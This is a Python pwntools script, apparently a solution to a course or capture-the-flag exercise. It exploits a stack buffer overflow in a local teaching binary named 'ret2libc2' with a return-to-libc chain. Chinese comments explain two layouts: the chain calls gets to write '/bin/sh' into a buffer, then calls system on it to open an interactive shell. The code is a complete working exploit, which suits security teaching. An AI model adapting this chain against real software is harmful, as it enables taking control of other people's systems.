#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2libc2: 没有 "/bin/sh"，先用 gets 把 "/bin/sh" 写到 buf2，再 system(buf2)。

两种等价布局（VARIANT 切换）:

A. 用 pop ebx; ret 消耗 gets 的参数:
    padding
    gets@plt
    pop_ebx_ret
    buf2            <- gets 的参数，被 pop ebx 吃掉
    system@plt
    0xdeadbeef      <- system 的假返回地址
    buf2            <- system 的参数

B. 不用 pop，让 buf2 同时当 gets 参数和 system 的假返回地址:
    padding
    gets@plt
    system@plt      <- gets 的返回地址
    buf2            <- gets 的参数；ret 后又是 system 的假返回地址
    buf2            <- system 的参数

课件地址:
    gets@plt      0x08048460
    system@plt    0x08048490
    pop ebx; ret  0x0804843d
    buf2          0x0804a080

TODO: ROPgadget 确认 pop ebx 的地址；换二进制后重找全部地址。
"""
from pwn import *
import os

context(arch='i386', os='linux', log_level='debug')

BIN = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'src', 'ret2libc2')

GETS_PLT   = 0x08048460
SYSTEM_PLT = 0x08048490
POP_EBX    = 0x0804843d
BUF2       = 0x0804a080
OFFSET     = 0x6c + 4

VARIANT = 'A'   # 'A' 或 'B'


def build_payload():
    if VARIANT == 'A':
        payload  = b'A' * OFFSET
        payload += p32(GETS_PLT) + p32(POP_EBX) + p32(BUF2)
        payload += p32(SYSTEM_PLT) + p32(0xdeadbeef) + p32(BUF2)
    elif VARIANT == 'B':
        payload  = b'A' * OFFSET
        payload += p32(GETS_PLT) + p32(SYSTEM_PLT) + p32(BUF2) + p32(BUF2)
    else:
        raise ValueError("VARIANT must be 'A' or 'B'")
    return payload


def main():
    sh = process(BIN)
    sh.sendline(build_payload())
    sh.sendline(b'/bin/sh')    # 第二次 gets 的输入
    sh.interactive()


if __name__ == '__main__':
    main()
